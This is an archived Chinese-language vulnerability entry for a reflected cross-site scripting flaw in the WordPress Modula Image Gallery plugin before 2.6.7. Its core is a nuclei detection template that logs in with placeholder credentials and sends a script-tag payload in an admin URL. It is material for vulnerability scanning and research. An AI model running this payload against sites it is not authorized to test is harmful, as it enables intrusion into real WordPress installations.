---
title: 'modula-image-gallery-xss: WordPress Modula Image Gallery <2.6.7 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Modula Image Gallery
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/modula-image-gallery-xss.yaml
biupoc_url: https://poc.biu.life/ti/viatFr9zvbSkYS8sQ25R55wS-ssJ7g5co3NF1V0LKfKgjS5v_VvhF-4bJiQVTdphZH_7YxPZzTNrDIO9g5mCYE41EaXOXcIawZsbblxWTXPGr2lgHXP5CdYAhadXX_tFX1Lb8r0
references:
- https://wpscan.com/vulnerability/ee248078-89ee-4cc0-b0fe-e932cd00db3e/
- https://patchstack.com/database/wordpress/plugin/modula-best-grid-gallery/vulnerability/wordpress-modula-image-gallery-plugin-2-6-6-reflected-cross-site-scripting-xss-vulnerability
- https://sucuri.net/blog/wordpress/vulnerability-patch-roundup-june-2022/
- https://really-simple-ssl.com/component/modula-best-grid-gallery/
- https://vdp.patchstack.com/database/wordpress/plugin/modula-best-grid-gallery/vulnerability/wordpress-modula-image-gallery-plugin-2-6-6-reflected-cross-site-scripting-xss-vulnerability
- https://seguridadwp.es/vulnerabilidades-wp/2022/06/modula-best-grid-gallery-modula-image-gallery-2-6-6-reflected-cross-site-scripti-9b66802a
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.1.0
---

# modula-image-gallery-xss: WordPress Modula Image Gallery <2.6.7 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/viatFr9zvbSkYS8sQ25R55wS-ssJ7g5co3NF1V0LKfKgjS5v_VvhF-4bJiQVTdphZH_7YxPZzTNrDIO9g5mCYE41EaXOXcIawZsbblxWTXPGr2lgHXP5CdYAhadXX_tFX1Lb8r0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Modula Image Gallery
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Modula Image Gallery 2.6.7 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.

## PoC

```yaml
id: modula-image-gallery-xss

info:
  name: WordPress Modula Image Gallery <2.6.7 - Cross-Site Scripting
  author: Akincibor
  severity: medium
  description: WordPress Modula Image Gallery 2.6.7 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.
  reference:
    - https://wpscan.com/vulnerability/ee248078-89ee-4cc0-b0fe-e932cd00db3e
    - https://wordpress.org/plugins/modula-best-grid-gallery
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
  tags: authenticated,wpscan,wp-plugin,xss,wp,wordpress,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/edit.php?post_type=modula-gallery&page=modula-addons&a"><script>alert(1)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '&a\"><script>alert(1)</script>&extensions='

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100eec863759981ea76a4ae986b2285664ad69e8149c80a1a861dd92b7f99d2726a022051fc77fd42257536ee7dda0f77435f1591eab70ce9e775f37671c94a2d6a61a8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_modula-image-gallery-xss-wordpress-modula-image-gallery-2-6-7-cross-site-scripting.yaml`](../../pocs/2025/2025_modula-image-gallery-xss-wordpress-modula-image-gallery-2-6-7-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/modula-image-gallery-xss.yaml
- https://wpscan.com/vulnerability/ee248078-89ee-4cc0-b0fe-e932cd00db3e/
- https://patchstack.com/database/wordpress/plugin/modula-best-grid-gallery/vulnerability/wordpress-modula-image-gallery-plugin-2-6-6-reflected-cross-site-scripting-xss-vulnerability
- https://sucuri.net/blog/wordpress/vulnerability-patch-roundup-june-2022/
- https://really-simple-ssl.com/component/modula-best-grid-gallery/
- https://vdp.patchstack.com/database/wordpress/plugin/modula-best-grid-gallery/vulnerability/wordpress-modula-image-gallery-plugin-2-6-6-reflected-cross-site-scripting-xss-vulnerability
- https://seguridadwp.es/vulnerabilidades-wp/2022/06/modula-best-grid-gallery-modula-image-gallery-2-6-6-reflected-cross-site-scripti-9b66802a
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.1.0
